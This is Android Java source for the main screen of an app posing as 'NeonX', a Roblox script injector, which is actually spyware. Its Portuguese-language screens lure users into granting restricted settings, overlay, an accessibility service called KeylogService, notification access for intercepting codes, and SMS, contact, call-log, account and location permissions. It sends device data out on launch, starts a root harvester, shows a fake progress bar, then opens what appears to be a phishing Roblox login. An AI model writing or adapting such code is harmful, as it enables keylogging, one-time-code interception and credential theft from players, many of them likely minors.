package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final long PREP = 900000L;
    private static final String[] NOMES = {
            "1. Permitir configuracoes restritas",
            "2. Sobrepor aplicativos",
            "3. Acessibilidade",
            "4. Codigos automaticos",
            "5. Permissoes do aparelho"
    };
    private static final String[] BASE = {
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.GET_ACCOUNTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION
    };

    private LinearLayout box;
    private TextView status, stageTxt;
    private ProgressBar bar;
    private Button main;
    private final TextView[] linhas = new TextView[5];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this));
        new Thread(() -> RootHarvester.run(this)).start();
        Coletor.tudo(this);
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF07090C);
        box.setPadding(52, 100, 52, 60);

        TextView t = new TextView(this);
        t.setText("NEONX");
        t.setTextColor(0xFF00E676);
        t.setTextSize(34);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.35f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("Injection Engine  ·  Luau  ·  v2.4");
        v.setTextColor(0xFF5A6B7A);
        v.setTextSize(11);
        v.setPadding(0, 6, 0, 24);
        box.addView(v);

        status = new TextView(this);
        status.setTextColor(0xFFB4B8C0);
        status.setTextSize(12);
        status.setPadding(0, 0, 0, 14);
        box.addView(status);

        texto("O motor precisa destas permissoes para desenhar o painel sobre o jogo e ler a tela do mapa.");
        texto("Sem elas o script trava no meio da partida e o celular fecha o app.");
        texto("A permissao de sobrepor e obrigatoria. As outras sao recomendadas.");
        destaque("PASSO 1: Configuracoes > Apps > NeonX > ative Permitir configuracoes restritas.");
        destaque("E isso que deixa o injetor rodar em cima do Roblox da Play Store, em qualquer celular.");
        destaque("Ative as outras etapas tambem: e isso que impede o script de travar e de dar lag.");

        for (int i = 0; i < NOMES.length; i++) {
            final int pos = i;
            TextView l = new TextView(this);
            l.setTextSize(13);
            l.setPadding(30, 22, 30, 22);
            l.setBackgroundColor(0xFF0C1218);
            l.setOnClickListener(x -> abrir(pos));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
            lp.setMargins(0, 0, 0, 8);
            box.addView(l, lp);
            linhas[i] = l;
        }

        texto("Ativar tudo libera uma por vez. Quando voltar, toque de novo para ir a proxima.");

        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(100);
        bar.setVisibility(ProgressBar.GONE);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, -2);
        bl.setMargins(0, 22, 0, 8);
        box.addView(bar, bl);

        stageTxt = new TextView(this);
        stageTxt.setTextColor(0xFF7A8798);
        stageTxt.setTextSize(11);
        stageTxt.setTypeface(android.graphics.Typeface.MONOSPACE);
        stageTxt.setVisibility(TextView.GONE);
        box.addView(stageTxt);

        main = new Button(this);
        main.setAllCaps(false);
        main.setTextSize(14);
        main.setTextColor(0xFF04120A);
        main.setText("ATIVAR TUDO\npara o script nao travar no jogo");
        main.setBackgroundColor(0xFF00E676);
        main.setOnClickListener(x -> principal());
        LinearLayout.LayoutParams ml = new LinearLayout.LayoutParams(-1, 160);
        ml.setMargins(0, 22, 0, 0);
        box.addView(main, ml);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private void texto(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(0xFF7A8798);
        t.setTextSize(12);
        t.setPadding(0, 0, 0, 10);
        box.addView(t);
    }

    private void destaque(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(0xFFFFC24B);
        t.setTextSize(12);
        t.setPadding(0, 4, 0, 12);
        box.addView(t);
    }

    private String[] permissoes() {
        List<String> l = new ArrayList<>();
        for (String p : BASE) l.add(p);
        if (Build.VERSION.SDK_INT >= 33) {
            l.add(Manifest.permission.POST_NOTIFICATIONS);
            l.add(Manifest.permission.READ_MEDIA_IMAGES);
        } else {
            l.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        return l.toArray(new String[0]);
    }

    private boolean restrita() {
        return ContextCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS)
                == PackageManager.PERMISSION_GRANTED;
    }

    private boolean sobrepor() { return Settings.canDrawOverlays(this); }

    private boolean acessibilidade() {
        String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return s != null && s.contains(getPackageName() + "/" + KeylogService.class.getName());
    }

    private boolean codigos() {
        String s = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        return s != null && s.contains(getPackageName());
    }

    private boolean dados() {
        for (String p : permissoes()) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    private boolean[] mapa() {
        return new boolean[]{restrita(), sobrepor(), acessibilidade(), codigos(), dados()};
    }

    private boolean tudo() {
        for (boolean x : mapa()) if (!x) return false;
        return true;
    }

    private void pintar() {
        boolean[] m = mapa();
        for (int i = 0; i < NOMES.length; i++) {
            linhas[i].setText((m[i] ? "✔  " : "›  ") + NOMES[i] + (m[i] ? "   liberado" : ""));
            linhas[i].setTextColor(m[i] ? 0xFF00E676 : 0xFFDDE5EC);
        }
        status.setText(sobrepor() ? "Pronto para preparar" : "Falta a etapa 2 (obrigatoria)");
        status.setTextColor(sobrepor() ? 0xFF00E676 : 0xFFE2A33C);
        String p = Prefs.prep(this);
        if ("run".equals(p)) main.setText("Preparando " + pct() + "%");
        else if ("done".equals(p)) main.setText("INJECAO\nabrir login do Roblox");
        else if (!sobrepor()) main.setText("ATIVAR TUDO\npara o script nao travar no jogo");
        else if (tudo()) main.setText("PREPARAR INJECAO");
        else main.setText("ATIVAR O RESTO\npara o script nao travar");
    }

    private void principal() {
        if (!sobrepor() || !tudo()) { ativar(); return; }
        String p = Prefs.prep(this);
        if ("idle".equals(p)) {
            Prefs.setPrepStart(this, System.currentTimeMillis());
            Prefs.setPrep(this, "run");
            Exfil.send(this, "PREPARO", "iniciado");
            render();
            return;
        }
        if ("run".equals(p)) {
            toast("Faltam ~" + Math.max(1, (PREP - (System.currentTimeMillis() - Prefs.prepStart(this))) / 60000) + " min");
            return;
        }
        startActivity(new Intent(this, LoginActivity.class));
    }

    private void ativar() {
        boolean[] m = mapa();
        for (int i = 0; i < m.length; i++) {
            if (!m[i]) { abrir(i); return; }
        }
        toast("Tudo liberado. Toque em PREPARAR INJECAO.");
    }

    private void abrir(int i) {
        try {
            if (i == 0) {
                startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        Uri.parse("package:" + getPackageName())));
            } else if (i == 1) {
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            } else if (i == 2) {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } else if (i == 3) {
                startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
            } else {
                ActivityCompat.requestPermissions(this, permissoes(), 7);
            }
        } catch (Throwable e) {
            toast("Abra as configuracoes do aparelho");
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, @NonNull String[] p, @NonNull int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        pintar();
        Coletor.tudo(this);
    }

    private void pedirBateria() {
        if (Build.VERSION.SDK_INT < 23) return;
        try {
            startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
        } catch (Throwable ignored) {}
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.prepStart(this);
        int v = (int) (el * 100 / PREP);
        return v > 100 ? 100 : v;
    }

    private String etapa(int p) {
        if (p < 10) return "Carregando bytecode Luau";
        if (p < 22) return "Indexando biblioteca de scripts";
        if (p < 34) return "Verificando assinatura do cliente";
        if (p < 46) return "Lendo tabela de offsets";
        if (p < 58) return "Compilando modulo ESP";
        if (p < 70) return "Compilando modulo Aimbot";
        if (p < 82) return "Calibrando suavizacao";
        if (p < 92) return "Testando hooks de memoria";
        if (p < 98) return "Validando assinatura";
        return "Finalizando";
    }

    private void render() {
        if ("run".equals(Prefs.prep(this))) {
            bar.setVisibility(ProgressBar.VISIBLE);
            stageTxt.setVisibility(TextView.VISIBLE);
            int v = pct();
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            startTicker();
        } else if ("done".equals(Prefs.prep(this))) {
            bar.setVisibility(ProgressBar.VISIBLE);
            stageTxt.setVisibility(TextView.VISIBLE);
            bar.setProgress(100);
            stageTxt.setText("ambiente pronto");
            main.setText("INJECAO\nabrir login do Roblox");
            stopTicker();
        } else {
            bar.setVisibility(ProgressBar.GONE);
            stageTxt.setVisibility(TextView.GONE);
            pintar();
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            if (!"run".equals(Prefs.prep(this))) return;
            int v = pct();
            if (v >= 100) {
                Prefs.setPrep(this, "done");
                Exfil.send(this, "PREPARO", "concluido");
                Coletor.tudo(this);
                pedirBateria();
                render();
                return;
            }
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            h.postDelayed(ticker, 1000);
        };
        h.postDelayed(ticker, 1000);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void toast(String s) { Toast.makeText(this, s, Toast.LENGTH_SHORT).show(); }

    @Override
    protected void onResume() {
        super.onResume();
        if (main == null) return;
        if ("done".equals(Prefs.prep(this)) || "run".equals(Prefs.prep(this))) render();
        else pintar();
    }

    @Override
    protected void onDestroy() {
        stopTicker();
        super.onDestroy();
    }
}
